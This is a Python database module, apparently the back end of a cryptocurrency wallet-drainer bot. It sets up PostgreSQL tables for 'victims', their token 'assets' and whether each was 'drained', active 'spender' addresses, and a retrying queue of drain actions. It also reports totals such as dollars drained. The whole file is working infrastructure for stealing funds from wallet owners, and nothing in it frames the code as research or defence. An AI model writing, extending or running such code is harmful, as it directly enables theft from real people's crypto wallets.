# bot/db.py
import asyncpg, json
from typing import Optional

class DB:
    def __init__(self, dsn): self.dsn = dsn; self.pool = None

    async def connect(self):
        self.pool = await asyncpg.create_pool(self.dsn, min_size=1, max_size=10)
        await self._migrate()

    async def close(self):
        if self.pool: await self.pool.close()

    async def _migrate(self):
        async with self.pool.acquire() as con:
            await con.execute("""
                CREATE TABLE IF NOT EXISTS victims (
                    id BIGSERIAL PRIMARY KEY,
                    address TEXT NOT NULL,
                    chain_id TEXT NOT NULL,
                    balance_usd NUMERIC DEFAULT 0,
                    status TEXT DEFAULT 'connected',
                    spender TEXT, tx_hash TEXT,
                    first_seen TIMESTAMPTZ DEFAULT now(),
                    last_seen TIMESTAMPTZ DEFAULT now(),
                    UNIQUE(address, chain_id)
                );
                CREATE TABLE IF NOT EXISTS assets (
                    id BIGSERIAL PRIMARY KEY,
                    victim_id BIGINT REFERENCES victims(id) ON DELETE CASCADE,
                    token TEXT, symbol TEXT,
                    amount NUMERIC DEFAULT 0, usd NUMERIC DEFAULT 0,
                    drained BOOLEAN DEFAULT FALSE, tx_hash TEXT
                );
                CREATE TABLE IF NOT EXISTS queue (
                    id BIGSERIAL PRIMARY KEY,
                    victim_id BIGINT REFERENCES victims(id) ON DELETE CASCADE,
                    chain_id TEXT, action TEXT, payload JSONB,
                    status TEXT DEFAULT 'pending', attempts INT DEFAULT 0,
                    tx_hash TEXT, created_at TIMESTAMPTZ DEFAULT now()
                );
                CREATE TABLE IF NOT EXISTS spenders (
                    address TEXT PRIMARY KEY,
                    chain_id TEXT, active BOOLEAN DEFAULT FALSE, label TEXT
                );
                CREATE TABLE IF NOT EXISTS settings (key TEXT PRIMARY KEY, value TEXT);
                CREATE TABLE IF NOT EXISTS events (
                    id BIGSERIAL PRIMARY KEY, kind TEXT, victim_id BIGINT,
                    payload JSONB, created_at TIMESTAMPTZ DEFAULT now()
                );
            """)
            # если старая схема INT — конвертим
            await con.execute("""
                DO $$ BEGIN
                  ALTER TABLE victims ALTER COLUMN chain_id TYPE TEXT;
                EXCEPTION WHEN others THEN NULL; END $$;
                DO $$ BEGIN
                  ALTER TABLE queue ALTER COLUMN chain_id TYPE TEXT;
                EXCEPTION WHEN others THEN NULL; END $$;
            """)

    async def upsert_victim(self, address, chain_id, balance_usd=0, spender=None):
        async with self.pool.acquire() as con:
            r = await con.fetchrow("""
                INSERT INTO victims(address, chain_id, balance_usd, spender, last_seen)
                VALUES($1,$2,$3,$4,now())
                ON CONFLICT (address, chain_id)
                DO UPDATE SET balance_usd=$3, spender=COALESCE($4, victims.spender), last_seen=now()
                RETURNING id
            """, address, str(chain_id), balance_usd, spender)
            return r["id"]

    async def top_victims(self, chain_id=None, limit=20):
        q = "SELECT * FROM victims"
        args = []
        if chain_id is not None:
            q += " WHERE chain_id=$1"; args.append(str(chain_id))
        q += f" ORDER BY balance_usd DESC NULLS LAST, last_seen DESC LIMIT ${len(args)+1}"
        args.append(limit)
        async with self.pool.acquire() as con:
            return await con.fetch(q, *args)

    async def victim_by_id(self, vid):
        async with self.pool.acquire() as con:
            v = await con.fetchrow("SELECT * FROM victims WHERE id=$1", vid)
            if not v: return None, []
            assets = await con.fetch("SELECT * FROM assets WHERE victim_id=$1 ORDER BY usd DESC", vid)
            return v, assets

    async def victim_assets(self, vid):
        async with self.pool.acquire() as con:
            return await con.fetch("SELECT * FROM assets WHERE victim_id=$1 AND drained=FALSE ORDER BY usd DESC", vid)

    async def set_status(self, vid, status, tx=None):
        async with self.pool.acquire() as con:
            if tx:
                await con.execute("UPDATE victims SET status=$1, tx_hash=$2, last_seen=now() WHERE id=$3", status, tx, vid)
            else:
                await con.execute("UPDATE victims SET status=$1, last_seen=now() WHERE id=$2", status, vid)

    async def enqueue(self, vid, chain_id, action, payload):
        async with self.pool.acquire() as con:
            r = await con.fetchrow("""
                INSERT INTO queue(victim_id, chain_id, action, payload)
                VALUES($1,$2,$3,$4) RETURNING id
            """, vid, str(chain_id), action, payload)
            return r["id"]

    async def next_queue(self):
        async with self.pool.acquire() as con:
            return await con.fetchrow("""
                SELECT q.*, v.address AS victim_address
                FROM queue q JOIN victims v ON v.id = q.victim_id
                WHERE q.status='pending' AND q.attempts < 3
                ORDER BY q.id LIMIT 1
                FOR UPDATE SKIP LOCKED
            """)

    async def queue_done(self, qid, tx):
        async with self.pool.acquire() as con:
            await con.execute("UPDATE queue SET status='done', tx_hash=$1 WHERE id=$2", tx, qid)

    async def queue_fail(self, qid, err):
        async with self.pool.acquire() as con:
            await con.execute("""
                UPDATE queue SET attempts=attempts+1,
                status=CASE WHEN attempts+1>=3 THEN 'failed' ELSE 'pending' END,
                tx_hash=$1 WHERE id=$2
            """, str(err)[:120], qid)

    async def pending_queue(self):
        async with self.pool.acquire() as con:
            return await con.fetch("""
                SELECT q.*, v.address FROM queue q
                JOIN victims v ON v.id=q.victim_id
                WHERE q.status='pending' ORDER BY q.id DESC LIMIT 30
            """)

    async def set_spender(self, address, chain_id, label="main"):
        async with self.pool.acquire() as con:
            await con.execute("UPDATE spenders SET active=FALSE WHERE chain_id=$1", str(chain_id))
            await con.execute("""
                INSERT INTO spenders(address, chain_id, active, label)
                VALUES($1,$2,TRUE,$3)
                ON CONFLICT (address) DO UPDATE SET active=TRUE, chain_id=$2, label=$3
            """, address, str(chain_id), label)

    async def get_spender(self, chain_id):
        async with self.pool.acquire() as con:
            r = await con.fetchrow("SELECT address FROM spenders WHERE chain_id=$1 AND active=TRUE LIMIT 1", str(chain_id))
            return r["address"] if r else None

    async def list_spenders(self):
        async with self.pool.acquire() as con:
            return await con.fetch("SELECT * FROM spenders ORDER BY active DESC, chain_id")

    async def set_setting(self, k, v):
        async with self.pool.acquire() as con:
            await con.execute("INSERT INTO settings(key,value) VALUES($1,$2) ON CONFLICT (key) DO UPDATE SET value=$2", k, v)

    async def get_setting(self, k, d=None):
        async with self.pool.acquire() as con:
            r = await con.fetchrow("SELECT value FROM settings WHERE key=$1", k)
            return r["value"] if r else d

    async def pause_worker(self): await self.set_setting("worker_paused","1")
    async def resume_worker(self): await self.set_setting("worker_paused","0")
    async def is_paused(self): return (await self.get_setting("worker_paused","0")) == "1"

    async def stats(self):
        async with self.pool.acquire() as con:
            return {
                "total": await con.fetchval("SELECT COUNT(*) FROM victims"),
                "drained": await con.fetchval("SELECT COUNT(*) FROM victims WHERE status='drained'"),
                "pending": await con.fetchval("SELECT COUNT(*) FROM queue WHERE status='pending'"),
                "usd_drained": float(await con.fetchval("SELECT COALESCE(SUM(usd),0) FROM assets WHERE drained=TRUE")),
                "usd_all": float(await con.fetchval("SELECT COALESCE(SUM(balance_usd),0) FROM victims")),
                "today": await con.fetchval("SELECT COUNT(*) FROM victims WHERE last_seen > now() - interval '24 hours'"),
            }

    async def victims_for_scan(self, limit=50):
        async with self.pool.acquire() as con:
            return await con.fetch("SELECT id, address, chain_id FROM victims ORDER BY last_seen DESC LIMIT $1", limit)

    async def update_balance(self, vid, usd):
        async with self.pool.acquire() as con:
            await con.execute("UPDATE victims SET balance_usd=$1, last_seen=now() WHERE id=$2", usd, vid)

    async def replace_assets(self, vid, assets):
        async with self.pool.acquire() as con:
            await con.execute("DELETE FROM assets WHERE victim_id=$1 AND drained=FALSE", vid)
            for a in assets:
                await con.execute("""
                    INSERT INTO assets(victim_id, token, symbol, amount, usd)
                    VALUES($1,$2,$3,$4,$5)
                """, vid, a.get("token"), a.get("symbol"), a.get("amount"), a.get("usd"))
